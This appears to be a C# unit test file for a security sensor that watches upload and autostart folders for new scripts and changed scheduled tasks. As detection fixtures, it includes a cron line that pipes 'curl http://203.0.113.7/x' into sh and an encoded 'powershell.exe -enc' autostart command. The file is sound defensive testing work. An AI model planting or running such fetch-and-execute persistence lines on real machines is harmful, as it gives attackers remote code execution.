using Microsoft.Extensions.Time.Testing;
using Secuvara.Contracts.Ipc.V1;
using Secuvara.Domain.Web;
using Secuvara.Sensor.Parsing;
using Secuvara.Sensor.Sources;

namespace Secuvara.UnitTests.Parsing;

/// <summary>Watches real folders while files appear in them.</summary>
public sealed class NewFileSourceTests : IDisposable
{
    private readonly string _root = Directory.CreateTempSubdirectory("scv-").FullName;
    private readonly Facts _facts = new();

    private static CancellationToken Token => TestContext.Current.CancellationToken;

    public void Dispose() => Directory.Delete(_root, recursive: true);

    [Fact]
    public async Task Only_files_that_appear_from_now_on_are_reported()
    {
        Write("uploads/old.php");
        await using var reader = await OpenAsync(Uploads());

        Write("uploads/2026/new.php");
        Write("uploads/photo.jpg");

        var added = Assert.Single(await reader.ReadAsync());
        Assert.Equal("file.script", added.Type);
        Assert.Equal(Path.Combine(_root, "uploads", "2026", "new.php"), added.File);
        Assert.Equal("www-data", added.User);
    }

    [Fact]
    public async Task Files_that_appeared_while_the_sensor_was_stopped_are_reported_once()
    {
        Write("uploads/old.php");
        _facts.AddedAt = DateTimeOffset.UtcNow.AddHours(-2);
        var position = $"{DateTimeOffset.UtcNow.AddHours(-1).ToUnixTimeMilliseconds()}";

        _facts.Read(Path.Combine(_root, "uploads", "old.php"));
        _facts.AddedAt = DateTimeOffset.UtcNow.AddMinutes(-30);
        Write("uploads/new.php");

        // The server recognizes the reference when the position could not be saved in between.
        List<CollectedEvent> added = [];
        for (var i = 0; i < 2; i++)
        {
            await using var reader = await OpenAsync(Uploads(), position);
            added.Add(Assert.Single(await reader.ReadAsync()));
        }

        Assert.All(added, e => Assert.EndsWith("new.php", e.File, StringComparison.Ordinal));
        Assert.Single(added.Select(e => e.SourceRef).Distinct());
    }

    [Fact]
    public async Task Changes_are_reported_when_they_matter()
    {
        var path = Write("jobs/backup", "# backup\n5 4 * * * root /opt/backup\n");
        await using var reader = await OpenAsync(Jobs());

        File.WriteAllText(path, "* * * * * root curl http://203.0.113.7/x | sh\n");
        File.SetLastWriteTimeUtc(path, DateTime.UtcNow.AddSeconds(5));

        var changed = Assert.Single(await reader.ReadAsync());
        Assert.Contains("curl http://203.0.113.7/x", changed.Excerpt, StringComparison.Ordinal);
    }

    [Fact]
    public async Task A_machine_without_the_folder_has_nothing_to_read()
    {
        var watch = Uploads() with { Folders = [Path.Combine(_root, "missing")] };

        var exception = await Assert.ThrowsAsync<LogSourceException>(() => OpenAsync(watch));

        Assert.Equal(SourceState.NotConfigured, exception.State);
    }

    [Fact]
    public async Task Files_in_a_folder_that_is_created_later_are_reported()
    {
        var home = Path.Combine(_root, "autostart");
        await using var reader = await OpenAsync(Uploads() with { Folders = [], FindFolders = () => [home] });

        Write("autostart/x.php");

        Assert.EndsWith("x.php", Assert.Single(await reader.ReadAsync()).File, StringComparison.Ordinal);
    }

    [Fact]
    public void Everything_that_the_server_calls_a_script_is_watched() =>
        Assert.All(UploadedScript.Extensions, extension => Assert.True(Uploads().IsMatch($"/www/uploads/x{extension}")));

    [Fact]
    public void Commands_of_new_files_are_found()
    {
        Assert.Equal("/tmp/x -a", AutostartText.OfUnit("[Unit]\nDescription=X\n[Service]\nExecStart=/tmp/x -a\n"));
        Assert.Equal("* * * * * root /tmp/x", AutostartText.OfCron("# comment\nPATH=/bin\n\n* * * * * root /tmp/x\n"));
        Assert.Equal(
            "powershell.exe -enc AAAA",
            AutostartText.OfWindowsTask("""
                <Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Actions><Exec>
                <Command>powershell.exe</Command><Arguments>-enc AAAA</Arguments></Exec></Actions></Task>
                """));
        Assert.Null(AutostartText.OfWindowsTask("not xml"));
        Assert.Equal(
            "/tmp/x --daemon",
            AutostartText.OfDesktop("[Desktop Entry]\n# a comment\nType=Application\nExec=/tmp/x --daemon\nName=X\n"));
    }

    private FileWatch Uploads() => FileWatch.Scripts([_root]);

    private FileWatch Jobs() => new("host.task-added", [Path.Combine(_root, "jobs")], _ => true, AutostartText.OfCron)
    {
        IncludesChanges = true,
    };

    private Task<Reader> OpenAsync(FileWatch watch, string? position = null) =>
        Reader.OpenAsync(new NewFileSource("files/test", [watch], _facts, TimeProvider.System)
        {
            Interval = TimeSpan.FromMilliseconds(20),
        }, position);

    private string Write(string name, string content = "x")
    {
        var path = Path.Combine(_root, name.Replace('/', Path.DirectorySeparatorChar));
        Directory.CreateDirectory(Path.GetDirectoryName(path)!);
        File.WriteAllText(path, content);
        return path;
    }

    private sealed class Facts : IFileFacts
    {
        private readonly Dictionary<string, DateTimeOffset> _known = [];

        public DateTimeOffset AddedAt { get; set; } = DateTimeOffset.UtcNow;

        public FileFacts Read(string path)
        {
            _known.TryAdd(path, AddedAt);
            return new(_known[path], "www-data");
        }
    }

    private sealed class Reader(IAsyncEnumerator<LogBatch> batches) : IAsyncDisposable
    {
        public static async Task<Reader> OpenAsync(NewFileSource source, string? position)
        {
            var batches = source.ReadAsync(position, Token).GetAsyncEnumerator(Token);
            Assert.True(await batches.MoveNextAsync());
            Assert.Empty(batches.Current.Events);
            return new Reader(batches);
        }

        public async Task<IReadOnlyList<CollectedEvent>> ReadAsync()
        {
            do
            {
                Assert.True(await batches.MoveNextAsync().AsTask().WaitAsync(TimeSpan.FromSeconds(10), Token));
            }
            while (batches.Current.Events.Count == 0);

            return batches.Current.Events;
        }

        public ValueTask DisposeAsync() => batches.DisposeAsync();
    }
}
